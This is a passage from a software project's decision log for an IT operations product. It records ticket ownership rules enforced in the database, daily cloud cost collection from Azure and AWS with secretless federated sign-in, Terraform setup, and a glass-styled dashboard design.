mode" line are the provider's. They are aligned with the column and never
hidden with CSS: the first is removed by a setting on a paid plan, the second
goes away when the app moves to a production Clerk instance. The Google
button keeps the product's blue; the same review noted that Google's own
guidelines prefer its light, dark or neutral button, which is an open
question for the owner and not a call made here. Field borders stay under
3 to 1 against the page, as recorded in `tests/design-tokens.test.ts`; with
visible labels a field is no longer identified by its border alone.

**A second outside review, of the finished change, found two faults that
would have shipped.** The status picture named the organization (above), and
the sign in and sign up pages had a picture at the address but no tag
pointing to it, because a page's own Open Graph block replaces the one it
would inherit and their pictures sit one folder up. Both are fixed and under
test. It also tightened the scope of the alignment rules, the address logic
for previews, and several tests that proved less than they claimed.

**What a test cannot hold.** Whether overlapping things fade as one and
whether a gradient shows stripes are judged by eye. The shift during load,
sideways scroll and the one h1 rule need a running browser, so they are in
`tests/e2e/accessibility.spec.mjs`, which now loads every public page at 320
pixels on a slowed connection and fails on any of the three. Run against the
live site before this change, that check fails on sign in and sign up and
passes everywhere else.

---

## 2026-12-26 — A ticket can have one owner: taken, never assigned, and the take is the database's

**Decided: assignment, deferred on 2026-07-30, now exists as one narrow
slice.** A ticket has at most one owner. An admin takes a free ticket for
themselves ("Take ticket"), and the owner or any admin of the org can hand it
back to nobody ("Hand it back"). The admin queue gains a "Who has it" column
and a "Nobody yet" view; the ticket page says who has it to everyone who can
see the ticket, the person who asked included. Migration 031, two columns on
`public.tickets`: `owned_by`, a Clerk user id stored as text exactly as
`submitted_by` is, and `taken_at`.

The 2026-07-30 ruling said priority and assignment wait for a queue long
enough to need triage, and that they land together with the technician tier.
That reasoning still holds for triage, and none of it is being built. What
changed is noticing that "who has this" is not triage. A team of three does
not need a priority field, but it does lose an afternoon when two people fix
the same printer, or when each assumes the other did. That is a visibility
problem, it exists at any queue length, and it has a fix that needs no new
role and no new workflow.

**Decided: what this deliberately is not.**

- *Not assignment to somebody else.* Nobody can put a ticket on another
  person. `take_ticket()` accepts a ticket id and nothing more, so there is
  no argument to name an owner with. A manager handing out work is a
  different feature with a different trust question, and it is not here.
- *Not reassignment.* A ticket never passes straight from one person to
  another, for any caller including the service role; a trigger refuses it.
  Changing hands is a hand back and then a take: two events, two actors, both
  in the trail. One click fewer was not worth a record that says a ticket
  moved without saying who let go of it.
- *Not teams, routing rules, priority, or a board.* All still deferred, for
  the reasons already written down.
- *Not the technician tier.* Admin grade means owner or admin, read from
  `org_members.role` through `is_org_admin()`, as everywhere else.
  Technician stays unactivated and cannot take.
- *Not coupled to status.* Taking a ticket does not move it to in progress,
  resolving it does not clear the owner, and an owned ticket's status is
  changed exactly as before by any admin or by its requester. Two facts, two
  controls. The screens do not offer Take on a resolved or canceled ticket,
  and "Nobody yet" lists only tickets still in play, because every ticket
  settled before this shipped has no owner and never will.

**Decided: the take is enforced in the database, as functions rather than a
policy.** User sessions hold no grant on `owned_by` or `taken_at`, for insert
or update. The whole write path is `take_ticket()` and `hand_back_ticket()`,
SECURITY DEFINER in the migration 019 shape. Row level security could not
carry this, for three reasons the migration spells out. Policies are per
command and not per column, and the admin update policy must keep working on
an owned ticket because that is how its status changes, so no policy can say
"only when nobody has it" about one column. A policy sees the old row or the
new row and never both, so it cannot tell a take from a steal. And the loser
of a race deserves an answer: under a policy, losing looks exactly like a
ticket that does not exist.

*Why not in the UI or the server action.* Two admins pressing Take at the
same moment is the entire feature. A check in application code is a read
followed by a write, and both readers see "free". Inside `take_ticket()` the
take is one statement, `update ... where owned_by is null`, so the second
caller waits on the first one's row lock, reads the row again, and updates
nothing. There is no window to close because there was never a second
statement. The function returns `already_taken` to the loser as a value, and
the screen says "Someone else just took this one" instead of showing an
error.

**Decided: the owner is a foreign key into `org_members`.** `(org_id,
owned_by)` references `(org_id, clerk_user_id)`, so an owner from another
organization is not refused by a check, it is unrepresentable. The key is
`on delete set null (owned_by)`: when the Clerk webhook removes a membership,
that person's tickets go back to nobody and the trail records it as the
system's doing. `submitted_by` has no such key and does not need one; a
ticket should outlive its requester's membership, and should not stay parked
on an owner who has left.

**Decided: both records, no new mechanism.** `ticket_events` gains `taken`
and `handed_back`, written by the same trail trigger as everything else.
`audit_log` gains `ticket_taken` and `ticket_handed_back` through a fanout
trigger in the migration 013 pattern. One departure from habit: the audit
vocabulary constraint is extended from what it holds when the migration runs
instead of being restated in full. Other unmerged work restates that same
list, and of two restated lists the later one silently drops the earlier
one's actions.

**Affects.** Any future assignment work starts from these rules or reverses
them here. A demoted admin keeps a ticket they already hold until they or an
admin hands it back; they cannot take another. Deleting an organization
clears owners on the way down, and the trail and audit triggers skip that
case by the migration 013 guard, proved in
`tests/isolation/ticket-owner-isolation.test.ts`. BRD F5 is now met for
ownership in this narrow sense, and still not for priority or assignment by
others.

---

## 2026-12-26 — A cloud connection is read the moment it is saved

Follows the entry below. Moving cost collection to a daily job left a new
connection with nothing to show for up to a day. This closes that gap
without bringing the cloud back into the monitoring sweep.

**Decided: the connect action starts one pull for the connection it just
saved.** It is the same pull the daily job makes, through the same code:
the whole answer or nothing, the same stamps, the same writes on the
service role through `src/lib/db/cost-collection.ts`. The action waits up
to eight seconds for it, so the page usually opens with numbers on it. Past
that the pull carries on behind the response and the page says to reload.
The pattern is the one a new monitor already uses for its first check.

**Decided: only a connection that has never had a good pull.** The rule is
one column: `last_success_at` is null. A new connection is pulled. Saving a
connection the daily job already reads pulls nothing, which matters on AWS,
where each cost request is billed to the customer. When the first try is
refused, usually because the cloud has not finished handing the new sign in
its role, connecting again is the retry, and the page says so.

**Decided: a pull and nothing more.** No spend alert, no expiry warning and
no savings tips at save. Those stay with the daily job. The job's heartbeat
is not touched either: that row says the scheduled job ran, and one admin
pressing Save must not make it look alive.

**It cannot fail the save.** The connection is stored before the pull
starts. Whatever the pull does, including a deployment missing its own
service role key, is logged by name and costs the wait until the next daily
run.

**Whose organization.** The row is found by the organization the save
resolved from the signed in session, together with the subscription or
account. Nothing from the form picks the organization.
tests/isolation/cost-collection-isolation.test.ts proves the read returns
nothing for another organization's subscription or account.

**Open.** The pull at save leaves the job's own `last_pull_at`, so the daily
job skips that connection for the rest of that UTC day and savings tips
first appear the day after. A first pull that outlives the response relies
on the host keeping the function alive, which is unproven until it runs
there. Nothing here has run against a real subscription or account.

**Affects.** `src/app/api/cron/collect-costs/first-pull.ts` (new),
`src/app/dashboard/costs/actions.ts`, `src/app/dashboard/costs/aws/actions.ts`,
`connectAzure` and `connectAws` (they now hand back the organization they
saved under), two scoped reads in `src/lib/db/cost-collection.ts`, and the
waiting and refused messages in `src/app/dashboard/_costs/lib.ts`.
tests/first-pull.test.ts covers the rule, the writes and the wait.

---

## 2026-12-26 — Cloud cost collection is its own job, and an unfinished Azure answer is refused whole

Two changes to how cloud costs are read. Both close a way the cost feature
could report something that was not true.

**Decided: an Azure answer that is not finished fails the pull.** The Azure
client reads a cost answer one page at a time and stops at five pages. When
the fifth page still named a next page, the client returned the rows it had
and the pull stored them as the month. It now throws `AzureApiError` with
the same sentence the AWS client uses for the same case, and the same
status of 200, because Azure did answer. Nothing from that pull is written.
The days stored by the last complete pull stay. The connection is stamped
`failed` through the path every other failure already takes, so the page
shows the admin the same notice as for a refused sign in. This holds for
both Azure roads, the Cost Management query and the usage details fallback.

**Decided: a next page address on another host also fails the pull.** The
client already refused to follow a `nextLink` that pointed away from
`management.azure.com`, since the request carries the customer's token. It
refused by stopping, which had the same result as the page cap: a short
answer stored as complete. It now fails the pull for the same reason. One
existing test expected the short answer and was changed to expect the
refusal.

**Why.** A low total is worse than no total. An admin who sees a small
month has no reason to doubt it, sets a budget against it, and gets no
alert. A failed pull says so on the page and keeps yesterday's complete
numbers. The AWS client was written this way from the start (entry of
2026-12-25); this brings Azure level with it.

**Decided: cost collection is a scheduled job of its own.** The Azure and
AWS pulls, the Azure savings tips and the cost alerts moved out of
`/api/cron/check-monitors` into `/api/cron/collect-costs`. The new route
uses the same bearer check as the sweep, `isAuthorizedCronRequest`, with
the same limit on wrong guesses, and creates no database client until the
check has passed. The sweep no longer imports a cloud client, a cost
function or the cost data layer. tests/cost-collection-separation.test.ts
walks the sweep's import graph and fails if any of them comes back.

**Why.** The pulls ran inside the sweep, after the monitor checks and
before the heartbeat stamp, and shared its sixty seconds. One pull can take
more than that by itself: the Azure client allows fifteen seconds a request
and up to five pages. A slow cloud could therefore end the sweep before it
stamped. The checks had run, but the watcher would report monitoring as
dead when only a cost request was slow. Monitoring is the product's first
promise and cost numbers are a day old by nature. The first must not
depend on the second.

**Decided: the job runs once a day from Vercel Cron.** `vercel.json` has
one `crons` entry, `0 6 * * *`, for the new route. Vercel sends a GET with
the project's `CRON_SECRET` as the bearer token, so the secret is not
copied anywhere new. Daily is how often the pulls ran in effect before:
the sweep called them every five minutes and a guard let each connection
through once per UTC day. That guard stays, so a second run on the same
day asks no cloud a second time. Six in the morning keeps the run clear of
UTC midnight, where a run that drifts across the date line would skip a
day. The route also answers POST, for a manual run or an extra schedule.

**Why Vercel Cron and not the sweep's scheduler.** The sweep is driven by
cron-job.org, which is configured by hand outside this repository (entry
of 2026-07-27). A schedule in `vercel.json` is reviewed, versioned and
deployed with the route it calls. The daily limit of the plan Talvext is
on is exactly the cadence wanted. It also means the two jobs do not share
a scheduler, so one outage does not stop both.

**Decided: the heartbeat table holds one row per job.** Migration 032
widens the check on `platform_heartbeat.id` from `'sweep'` to `'sweep'` or
`'costs'` and inserts the second row. The cost job stamps `costs`; the
sweep stamps `sweep`; neither can move the other. The columns, the trigger
that counts runs and the grants are unchanged. A second row was chosen over
new columns because every reader already names its row by id, and over a
new table because the grants and the trigger would have had to be written
again and kept in step. `readCostCollectionHeartbeat` in
`src/lib/db/heartbeat.ts` is the matching read, with its own threshold of
fifty hours: one missed day is forgiven, two are not.

**Decided: anon sees the sweep row only.** The policy that let anon read
the table is replaced by one scoped to `id = 'sweep'`. Anon reads this
table for the public freshness endpoint and nothing public reads the cost
row. Signed in sessions read both rows, as they read the one before. The
rows still name no organization.

**Decided: a tenant's failed pull is not a failed run.** `last_success_at`
on the `costs` row is held back only when the job could not do its own
work: list the connections, read the plans, read the alert routing. One
organization's refused sign in is that organization's stale numbers and is
shown on its own page. Counting it against the job would make the job look
broken whenever any customer let a credential expire.

**Decided: one run does what fits and leaves the rest.** The job works the
connections oldest attempt first and stops starting new ones after thirty
five seconds. A connection it did not reach is not stamped, so it is still
due on the next run. Each connection runs inside its own error boundary,
so one that throws does not stop the next.

**Affects.** A new connection now gets its first numbers within a day, not
within minutes, because nothing pulls between daily runs. The waiting
message on the cloud costs page says so. (The entry above this one closes
that gap with a pull at save.) docs/RUNBOOK.md describes the job,
its manual run, its heartbeat row and an optional hourly POST from
cron-job.org that shortens the wait. Database access for the job is in
`src/lib/db/cost-collection.ts`; the route holds no query. The four step
files moved from `check-monitors/` to `collect-costs/` unchanged in
behavior. tests/isolation/heartbeat-isolation.test.ts now proves every
earlier property on both rows and adds the anon scope and the separation
of the two stamps. tests/isolation/cost-collection-isolation.test.ts
proves the service role queries stay inside one organization.

**Open.** Nothing here has run on Vercel or against Azure or AWS. That
Vercel Cron sends the bearer token, and that the plan allows a daily job,
are read from Vercel's documentation, not observed. Nothing outside the
deployment watches the `costs` row, so a job that stops running is noticed
only when an organization's page reports stale numbers two days later. The
usage details fallback reads up to five thousand records for a window of up
to two months; a busy subscription on that road will now fail every pull where it used to
store a short month, and needs a narrower request or a higher bound before
it can succeed. Azure Advisor's list of savings tips still stops at three
pages without saying so. Two runs at the same moment can both pull the same
connection, as two sweeps could before. Migration 032 must be applied to
the hosted database with this change; until it is, pulls run and every run
reports that its heartbeat could not be written.

---

## 2026-12-26 — The dashboard is glass throughout, as approved on the preview

**Amends.** The entry below, written hours earlier, put glass on the
navigation layer only and kept every table solid. That followed an outside
review's advice and it changed a look the owner had already approved on the
local preview. The owner's ruling: the approved look is the one to build.

**Decided.** The rail, the count strip, the filter and the three dashboard
tables are panes of glass over a softly lit page. The filter is one pill
holding its choices. The primary action is a pill. These are the preview's
own values, moved into `globals.css` as `.glass-panel`, `.glass-seg` and
`.pill-primary`.

**What keeps it readable.** The review's worry was legibility, and it was a
fair one, so it is now a test instead of a restriction.
`tests/dashboard-glass.test.ts` works out the brightest the page can be
under a pane, with the palest fill a pane has, and fails if the dimmest text
a pane carries drops under 4.5 to 1 there. A stronger glow or a thicker fill
has to get past that number. Reduced transparency still falls back to solid
surfaces, and touch controls on a narrow screen are still 44px.

**Narrow screens.** The layout is checked from 320px, the width of a small
or folded phone, up through a foldable opened flat. The phone layout, top
bar and menu drawer, now holds until 1024px: at 768px the open rail left
the page 458px, narrower than on the phone it had just grown from.

**The assistant on a narrow screen.** It floats bottom right on every
screen, a phone included, as approved. After the outside review it was
moved into the top bar below 1024px, because floating over a phone's page
it covered the filter at 320px and a table row at 390px. That move was
reversed on 2026-12-27: the owner's ruling is that the assistant belongs
bottom right on a phone too, the way a phone app places its main floating
action. What answers the review instead is room: every page ends with a
spacer on a narrow screen, so the last row always scrolls clear of the
pill, and both the pill and the spacer add the phone's bottom safe area
inset so neither sits under the home indicator.

**The warm glow is named, and allowed by name.** The approved background
has one warm light in its lower right corner. Green, amber and red are
reserved for status, and the reserved color test caught the glow as an
amber literal once the whole suite ran on this branch. The look is the
spec, so the glow stays. It is now the token `--ambient-warm`, the test
allows the `--ambient-*` name the way it allows status and wash, and a
second test holds the token to its single use in the page background. It
has no Tailwind color alias, so it cannot reach text, a border or a mark.

**After an outside review of this look.** A second review was pointed at
the approved look itself and told not to argue with it. What it found and
what changed: the primary action was drawing as a rectangle because the
shared button's radius beat the pill; the current filter choice and menu
item were marked by lift alone at about 1.5 to 1, and now carry a hairline
ring; the open menu is a dialog, above the assistant, with the page behind
it inert; the menu scrolls inside itself on a short screen; a table's pane
is its wrapper, so the shadow is no longer cut; and high contrast mode
keeps the status shapes and the current choice. The worst case contrast
test covers the rail at the top edge of the screen. Measured on the
rendered page, the lowest text contrast found was 5.47 to 1.

**Affects.** `src/app/globals.css`, `src/app/dashboard/_home/ui.tsx`,
`src/app/dashboard/_shell/ask-talvext-widget.tsx`,
`src/app/dashboard/_shell/dashboard-shell.tsx`,
`src/components/status-mark.tsx`. Other signed in pages are not yet moved
onto these classes.

## 2026-12-26 — The signed in frame gets a glass finish, on the navigation layer only

**Amends.** The 2026-12-25 entry below took the landing page's cable video
off every signed in screen and left the frame on the plain page background.
That stands. What changes is the frame itself: the rail, the narrow top bar
and the menu drawer are now glass, over a page lit by two soft glows.

**Why.** The owner asked for the finish after using the plainer dashboard:
the layout was right and the surface looked unfinished. The first preview
put the same blur on everything, tables and forms included. An independent
review of that preview made the objection that decided this entry: one
treatment on every surface flattens the hierarchy, and a blurred, translucent
table is harder to read than a solid one for no gain.

**Decided: glass is for chrome, solid is for content.** The rule is the one
the operating systems this look borrows from already follow. A surface that
holds navigation or a floating control may be glass. A surface that is read
at length (a table, a form, a document, a ticket thread) is solid. The
dashboard's count strip and tables are unchanged by this entry on purpose.

**Decided: the page is lit, not filmed.** Glass over a flat color is a gray
box, so the frame's root paints two fixed radial glows over the page color
(`.dash-lit`). No image, no video, nothing that moves.

**Decided: the finish has an off switch the user already owns.** Under
`prefers-reduced-transparency: reduce` the three glass classes fall back to
the card color with no blur. tests/dashboard-glass.test.ts holds that, and
holds the content rule by refusing a glass class inside the dashboard body.

**Decided: touch controls in the narrow layout are 44px.** The menu button
and every row of the drawer. WCAG 2.2 AA asks for 24; 44 is the size a thumb
hits on the first try, and this menu is used on a phone in a hallway.

**What this does not decide.** Whether the panes of the staff home and the
cloud costs screens (`.glass-pane`) keep their glass. They hold content, so
by this rule they should not, and they are left alone until those screens
are next touched.

---

## 2026-12-25 — The home is one dashboard again, and the admin menu lists every section in plain words

**Supersedes.** This replaces three rulings in the 2026-12-24 entry "The
redesign starts: Today replaces the Overview, and the admin menu becomes four
doors": that Today is the admin home, that Today wears the landing page's
look, and that the admin menu is four doors. It also replaces the ruling in
the 2026-12-24 cloud costs entry that cloud costs is a tab under Computers
and has no place on the home page. Everything else in both entries stands,
including Billing as a Settings tab and the staff home as one screen with one
action.

**Why.** The owner used the build and found Today confusing. One pane per
thing with a headline above it did not say how much was wrong or where to go
next, and four doors hid the sections an IT person looks for by name. The
landing page's cable video behind signed in screens was distracting on a
page that is read many times a day. The owner approved a plainer sketch
modeled on the list pages of the products this one sits beside (Jira,
Zendesk, Better Stack): small type, one real table, counts in one thin
strip.

**Decided: `/dashboard` is one dashboard.** A greeting on the organization's
clock, one sentence that says what is wrong, and when monitoring last ran.
Under it a strip of linked counts: systems down out of how many are watched,
open outages with how many recovered today, tickets waiting with how many
are in progress, and items running low out of how many are stocked. Each
count is the same number the page it links to shows. Then one table, "Needs
your attention", with the columns Status, What, Type, From and Since, and
three filters (All, Systems, Requests) that are plain links carrying
`?show=`, rendered on the server. A ticket raised for an outage that is
still open still folds into that outage's row, so the table can list fewer
rows than the strip counts. Below the table sit the items that are running
low. The pane per thing, the display size headline and the "recovered
today" pane are gone; the code lives in `src/app/dashboard/_home/`, logic in
`lib.ts` and markup in `ui.tsx`.

**Decided: status is still a shape and a word.** Every row's status goes
through `StatusText`, so the table follows accessibility rule 9 with no new
vocabulary: a diamond for down, a ring for waiting.

**Decided: cloud costs show on the dashboard only when a cloud is
connected.** With an Azure subscription or an AWS account connected, the
strip gains a fifth count, this month's spend against the budget, and a
table lists each account with what it has cost so far and its budget. With
nothing connected neither appears, and the page says nothing about cloud
costs at all. Totals are only added up within one currency, a budget total
appears only when every account has a budget, and an account that has not
reported this month reads "Nothing yet" and never as zero.

**Decided: the admin menu is eight items, named in plain words.** Dashboard,
Systems, Outages, Tickets, Documents, Inventory, Cloud costs, Help. Settings
keeps its own row at the foot of the menu. Systems is the Monitors page and
Outages is the Incidents page; both pages now carry the menu's name in their
title and heading. No route moved. Each item lights on its own route and the
pages under it, so the `also` list in nav-items.ts is gone, and so is the
Computers tab strip that joined Monitors, Inventory and Cloud costs. A small
count sits beside Systems, Outages, Tickets and Inventory when there is
something to do, with words for a screen reader ("2 down"). The layout reads
the four counts for admins only, in parallel, through `src/lib/db/`. The
member menu is unchanged.

**Decided: signed in screens sit on the plain background.** The cable video
and its veil are removed from every dashboard screen and the component is
deleted. The staff home and the cloud costs screens keep their glass panes,
now over the plain page color, until each is redesigned in turn. The landing
page keeps its video.

**Kept: the stale sweep rule.** When monitoring has not run recently, the
sentence says the numbers are stale and never that nothing is down, whatever
the lists say. A system that failed one check with no outage open yet is
named in the sentence as being checked again. An organization with no systems
is told none are being watched yet, not that all is well.
tests/dashboard-home.test.ts pins all three.

**Not built yet, on purpose.** The approved sketch also shows a search box, a
"Who has it" column on the attention table, and a "Who has what" board that
lists each IT person beside the work they hold. None of the three is built.
The board and the column need a ticket to have an owner, which the schema
does not record yet, and search needs its own design. Nothing on the page
stands in for them.

**Affects.** A new admin section is a new entry in `ADMIN_NAV` with its own
route, and an icon in nav-icons.tsx. tests/dashboard-nav.test.ts pins the
eight labels, their order and what each one lights. A new count beside a
menu item needs a function in `src/lib/db/` and a label in `navCount`.
README.md and docs/DEMO.md were written before the redesign and still describe
the Overview screen and the Monitors and Incidents menu names.

**Open.** Three choices were made while building and wait for the owner. The
count beside Tickets is tickets nobody has picked up, to agree with the
Tickets page, where the sketch showed waiting and in progress together. "New
ticket" on the dashboard opens the create ticket form directly. And cloud
costs appear for any organization with a connection, without checking the
plan again. The two browser scripts that walk the menu
(tests/e2e/dashboard-sidebar.spec.mjs, tests/e2e/inventory.spec.mjs) were
updated to the new labels and have not been run.

---

## 2026-12-25 — AWS costs on the cloud costs page, connected with no stored secret

**Decided.** Talvext now reads what an AWS account costs and shows it on
the same cloud costs page as an Azure subscription: the month, the days,
where it went, a budget and the two spend alerts. Migration 030 adds
`aws_connections` and `aws_daily_costs` with the same row level security,
column grants and audit trigger as the Azure tables. This goes past the
BRD, which names Azure only (F23). It is here because the page was built
around a day, a total and a list of services, and AWS reports the same
three things.

**Decided: there is no password way for AWS.** The only way to connect is
the one Azure got second: the customer's account trusts the identity token
the hosting platform issues to the running app. The customer makes an IAM
identity provider for that issuer and a role, `talvext-cost-reader`, that
only that identity may assume. Talvext trades the token for credentials
that last fifteen minutes, uses them for one request, and drops them. An
`aws_connections` row holds an account id and a role name. It has no
column a secret could sit in, and a test reads the column list to keep it
so. Where the deployment cannot issue a token, the connect page says AWS
cannot be connected there and shows no form.

**Decided: the same audience rule, checked together with the subject.**
The audience is `api://talvext/org/<organization row id>`, built by the
function the Azure path already uses, from the session's organization at
connect time and from the connection row's organization in the sweep. The
form supplies the role and nothing else. The role's trust policy uses
`StringEquals` on both the audience and the subject of the token. An admin
who pastes another company's role is shown to AWS with their own
organization's audience, and that company's role refuses it.

**Decided: one permission.** The role's inline policy allows
`ce:GetCostAndUsage` and nothing else. No managed policy is attached.

**Decided: one request per account per day, because AWS charges for it.**
Cost Explorer bills the customer's account one cent for each API request.
The sweep pulls each account once per UTC day, stamps the attempt whether
it worked or not, and never retries inside a day. A long answer is followed
for at most five pages, since every page is a billed request. An answer
still unfinished at that bound is refused whole and the pull is marked
failed: a total built from part of an answer would be too low and would
look like a real one. The connect
step proves the role with the token exchange alone, which costs nothing,
and makes no cost request. The connect page states the charge in plain
words: about one cent each time, about thirty cents a month for an account.

**Decided: the newest day shown is yesterday.** Azure is asked for the
month to date. AWS is asked for a range that ends at today, and the end of
the range is not included. Whether AWS accepts an end date in the future
could not be confirmed from its documents, so the request never contains
one. The connection pane says so.

**Decided: a hand written signer, no SDK.** Requests are signed with
Signature Version 4 using `node:crypto`. The signer is proven against the
worked example AWS publishes, down to the signature. The AWS SDK was not
added: the need is two requests, and the Azure client is hand written too.

**Decided: alerts are shared, not copied.** The budget and unusual day
alerts run through the same pure functions and the same message builders as
Azure, which now take a cloud name and default to Azure. No Azure sentence
changed and no existing alert test was edited. AWS has no password, so it has
no expiry alert. Azure Advisor has no counterpart here: savings tips are
not shown for an AWS account.

**Decided: an admin may point a connection at a different role in the same
account.** It is one update of one column, it is written to the audit log
as a connect, and the table refuses a role whose account differs from the
row's. Azure replaces the row in that case. Here the budget and the pull
history are worth keeping, and there is no secret whose handling a swap
would have to prove.

**Decided: the setup also exists as Terraform.** `infra/aws-cost-reader`
makes the same three objects as the commands. The `terraform` CI job now
runs once for each module, and still holds no cloud credential.

**Open.** Nothing here has run against AWS. The signing name of the cost
service, that the token exchange accepts a form post, how many rows one
page holds and how the service answers before Cost Explorer is switched on
are taken from memory or by analogy, not from a document read during this
work. An account that already has an identity provider for the same issuer
cannot run the first command twice, which matters when two Talvext
organizations share one AWS account. A management account may report the
costs of every account under it. Only the commercial AWS partition is
accepted. Migration 030 must be applied to the hosted database before this
merges. With the job now a matrix, its two checks have new names, which
matters if branch protection names the old one. The report is
docs/reports/aws-costs/README.md.

---

## 2026-12-25 — The Azure setup as Terraform, and a CI job that holds no cloud credential

**Decided.** `infra/azure-cost-reader` is a Terraform module that creates
the Azure side of a secretless cost connection: an app registration, its
service principal, a federated credential and one role assignment. It is
the first infrastructure code in this repository. The commands on the
connect page stay; the module is the reviewable, versioned, removable form
of the same four objects.

**Decided: the module enforces the audience rule itself.** Its `audience`
variable only accepts `api://talvext/org/<id>`. The shared default that
Microsoft suggests and a wildcard are refused at plan time. The tenant
boundary from the entry below therefore does not depend on the customer
copying a value correctly.

**Decided: CI checks it with no cloud credential.** A fourth CI job,
`terraform`, runs `fmt -check`, `init -backend=false -lockfile=readonly`,
`validate` and `test`. The tests use mocked providers. The job's token can
read the repository and nothing else, and it never plans or applies. A job
that could reach a tenant from a pull request would be a larger risk than
the module it protects.

**Decided: the lock file is committed, state is not.** Provider versions
and checksums for Linux and Mac are in `.terraform.lock.hcl`. State files,
the provider cache and any filled in variables file are gitignored.

**Decided: the promises are asserted twice.** Terraform's own tests pin the
role, the scope and the refusals. tests/infra-terraform.test.ts pins, from
the app's suite, that the module has no password resource and that the CI
job has no secret, plan or apply. The second runs wherever `npm test` runs,
including where Terraform is not installed.

**Open.** The job has not run on GitHub yet and the module has not been
applied to a live tenant. The report is docs/reports/infra-as-code/README.md.

---

## 2026-12-25 — A second way to connect Azure: workload identity federation, no stored secret

**Decided.** An Azure subscription can now be connected without a password.
The customer's app registration gets a federated credential that trusts the
identity token the hosting platform issues to the running Talvext app.
Talvext presents that token to Microsoft Entra as a client assertion and
gets back the same short lived access token the password path gets.
Migration 029 adds `auth_kind` (`secret` or `federated`) to
`azure_connections`, makes `encrypted_secret` nullable, and adds a check
constraint so the kind and the secret can never disagree. This goes past
the BRD's F23, which names a service principal with a secret. It is here
because a secret that does not exist cannot leak, and does not need a
reminder to replace it.

**Decided: both ways stay.** The password connection is not removed and no
existing row changes. Federation only works where the deployment can issue
an identity token, which rules out local development and any host other
than the platform. Where it cannot, the connect page does not offer it.

**Decided: the audience names the organization, and that is the tenant
boundary.** Every customer trusts the same issuer and subject, because
there is one Talvext app. With a shared audience as well, an admin of one
organization could paste another company's tenant and appId (neither is a
secret) and Talvext would sign in as itself and read the wrong costs: the
confused deputy problem. So each token is requested with the audience
`api://talvext/org/<organization row id>`, and each customer's federated
credential pins their own. The id comes from the session's organization at
connect time and from the connection's own row in the sweep, never from the
form. `federationAudience` is the only place the audience is built and it
throws on anything that is not a row id. Microsoft recommends one shared
audience value for the general case; a custom one is allowed, and this
design depends on that.

**Decided: the trust shown to the customer is read from a real token.** The
connect page asks the platform for a token and prints that token's issuer,
subject and audience into the commands. Nothing is configured by hand, so
the page cannot drift from what Azure will see. If the token that comes
back does not carry the audience that was asked for, the page offers only
the password way.

**Decided: the kind is set at insert and holds no update grant.** Changing
how a connection signs in replaces the row, the same as changing its
service principal, and the audit log shows a disconnect and a connect. The
old secret is deleted with the old row. The budget is carried across.

**Decided: the password path keeps its order.** Azure is asked before the
database is touched, as tests/azure-connect.test.ts has always pinned. The
federated path has to read its organization id first, because the audience
is made from it. It still writes nothing until Azure has said yes.

**Decided: one new dependency, `@vercel/oidc`.** It is the platform's own
library for reading its identity token and exchanging it for one with a
custom audience. Writing that exchange by hand would mean owning an
undocumented endpoint.

**Open.** None of this has run against a live Azure tenant or the
platform's token service. Three things are unproven until it does: that
Entra accepts the custom audience, that the token is available to the
scheduled sweep and not only to page requests, and how long a new federated
credential takes to be accepted (the refusal message tells the admin to
wait a few minutes and try again). Migration 029 must be applied to the
shared Supabase project before this merges. The report is
docs/reports/azure-secretless/README.md.

---

## 2026-12-25 — Ways to spend less: Azure Advisor's cost recommendations on the cloud costs page

**Decided.** The daily pull now also asks Azure Advisor for its cost
recommendations (an idle virtual machine, an unattached disk, a database a
size too big) and the cloud costs page lists the five most valuable under
"Ways to spend less". Migration 028 adds `azure_recommendations` and two
sweep owned columns on the connection saying when Advisor was last asked
and whether it answered. This goes past the BRD's F23, which stops at
showing spend. It is here because a number with no next step is half a
feature: the page already says what the month cost, and Azure already knows
where it is overpaying.

**Decided: no new permission.** The Cost Management Reader role the connect
step already grants includes reading Advisor recommendations. Nothing
changes in what a customer runs, and Talvext still cannot change anything
in their cloud. It reads the advice. It never acts on it.

**Decided: the sentences are Azure's, the frame is ours.** A recommendation
is shown in Azure Advisor's own words, so what the admin reads matches what
they find in the Azure portal. That means the no hyphens rule for product
copy does not reach inside those sentences: rewriting a vendor's
recommendation would make it ours, and we could get it wrong. Everything
around them (the title, the empty state, the note, the estimate labels) is
Talvext copy and keeps the rule. The pane's note says whose suggestions
they are.

**Decided: a year is claimed only when Azure says a year.** Advisor sends
two figures. `annualSavingsAmount` is a year by its name. Microsoft's
reference documents no period for `savingsAmount`, so the page labels it
"estimated" and claims no period. No figure is "No estimate", never zero.

**Decided: it is a current set, not a history.** Each answered ask replaces
the stored set, so a recommendation Azure drops is gone the same day. A
refused ask leaves the set alone and is recorded as failed, and the page
then shows no list at all: a list of unknown age reads as current.

**Decided: advice is extra, and behaves like it.** A refusal from Advisor
never marks the cost pull as failed. One attempt a day, no retry.

**Decided: advice does not outlive its connection.** Cost history survives
a disconnect on purpose. Recommendations do not: with no credential nothing
can refresh them, and stale advice about someone's resources is worse than
none. A definer trigger removes that one subscription's rows when its
connection is deleted, because the admin who disconnects holds no grant on
the table. Replacing a service principal with a different one is a delete
and an insert (recorded 2026-12-24), so that also clears the set until the
next daily check.

**Decided: this is the one place a resource name is stored.** The 2026-08
ruling was no per resource cost detail. A recommendation is about a
resource, so its name is kept: admin readable only, by row level security,
and never in a log. Per resource cost is still not stored.

**Open.** No call has reached the real Advisor API from this branch. The
response shape is taken from Microsoft's reference and parsed defensively:
the keys inside `extendedProperties` are not documented there, so an
unexpected shape yields "No estimate", not a wrong number. Whether Cost
Management Reader returns every recommendation in practice is unverified.
Migration 028 joins 026 and 027 in needing to be applied to the shared
Supabase project before a merge.

---

## 2026-12-25 — Cloud costs learns to speak up: budget, password expiry and unusual day alerts

**Decided.** The daily Azure pull now ends with three checks, each of which
can send one alert to the org's notification email and Discord webhook:

- **Budget.** The first day the month to date reaches the budget. One per
  month per subscription, the ruling migration 026 already recorded.
- **Password expiry.** At fourteen days, at three days, and once it is gone:
  the certificate bands (migration 020), which 026's own column comment
  promised and never had a ledger for.
- **Unusual day.** A finished day that cost far more than a typical one.

Migration 027 adds the two missing ledgers and one trigger. The rules are
pure functions in `src/lib/azure/alerts.ts`; the step that reads, sends and
stamps is `src/app/api/cron/check-monitors/azure-alerts.ts`, handed its
three side effects so the order can be tested without a database.

**Decided: what "unusual" means, in terms an admin can check.** A day is
compared with the median of the two weeks before it, and all three must
hold: at least one and a half times that median, at least 5 more in the
subscription's currency, and beyond the subscription's own normal swing
(median plus three scaled median absolute deviations). The median, so one
earlier spike does not raise the bar for the next. Today is never judged,
it is still filling in. The last three finished days are, because Azure
